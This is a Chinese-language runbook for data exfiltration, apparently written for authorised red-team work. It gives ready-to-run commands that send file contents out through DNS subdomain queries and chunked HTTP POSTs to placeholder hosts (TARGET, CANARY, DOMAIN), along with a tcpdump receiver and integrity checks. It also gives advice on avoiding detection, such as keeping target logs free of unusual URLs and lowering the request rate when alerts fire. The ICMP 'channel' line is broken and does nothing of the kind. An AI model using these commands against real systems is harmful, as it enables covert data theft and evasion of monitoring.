# 数据外带

## 入口

先确认三件事：能读到什么、能出网什么、对方看什么日志。三条缺一条就回退重评。

```bash
# 出网面：DNS、ICMP、HTTP(S)、原始 TCP
dig @TARGET test.${DOMAIN}
curl -s -o /dev/null -w '%{http_code}' https://CANARY
# 本地可见出口
ss -tnp | head -20
```

## 命令

按通道选一种，不叠加：

```bash
# DNS 通道（每标签 ≤63 字节）
data=$(base64 -w0 SAMPLE | cut -c1-60)
dig @TARGET "${data}.${DOMAIN}"

# HTTP 通道（分段，带序号，接收端可重组）
split -b 3000 SAMPLE chunk-
for f in chunk-*; do curl -s -X POST --data-binary "@$f" "https://CANARY/${f}"; done

# ICMP 通道（低速，仅当 TCP 全封）
python3 -c "import dns.resolver;print('ok')" >/dev/null 2>&1 || echo no-dns
```

接收端记录必须落时间与序号，便于核对完整性：

```bash
# 接收侧
tcpdump -i any -n 'port 53' -l | grep -o '[a-z0-9+/=]\{20,\}' >> recv.log
```

## 判据

| 判据 | 阈值 |
|---|---|
| 单通道吞吐 | DNS ≥ 20 字节/秒；HTTP 按带宽 |
| 丢包可识别 | 序号缺口能定位到具体段 |
| 日志噪声 | 目标侧只留常规解析记录，不留异常 URL 形态 |

外带前先算体积：超 10 MB 不硬传，改分批并与发起方确认窗口。

## 产出

一条可复跑的命令 + 一份完整性核对：

```text
通道：DNS
段数：12
送达：12/12（recv.log 序号 1..12 连续）
校验：sha256 与源文件一致
```

## 复核

外带前后各跑一次，两次结果写进回执：

```bash
sha256sum SAMPLE > before.txt
# 外带后
sha256sum -c before.txt
```

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| DNS 全 NXDOMAIN | 权威服务器未配置或过滤 | 改 HTTP 通道 |
| 900 秒超时 | 出口限速 | 减小分段、加间隔 |
| 接收端乱序 | UDP 无序 | 用带序号的文本协议重组 |
| 目标告警 | 高频短连接 | 降频或换长连接 |

## 边界

只处理授权范围内的样本；不上传第三方数据，不做凭据文件兜底。缺授权时标「未验证」并停。
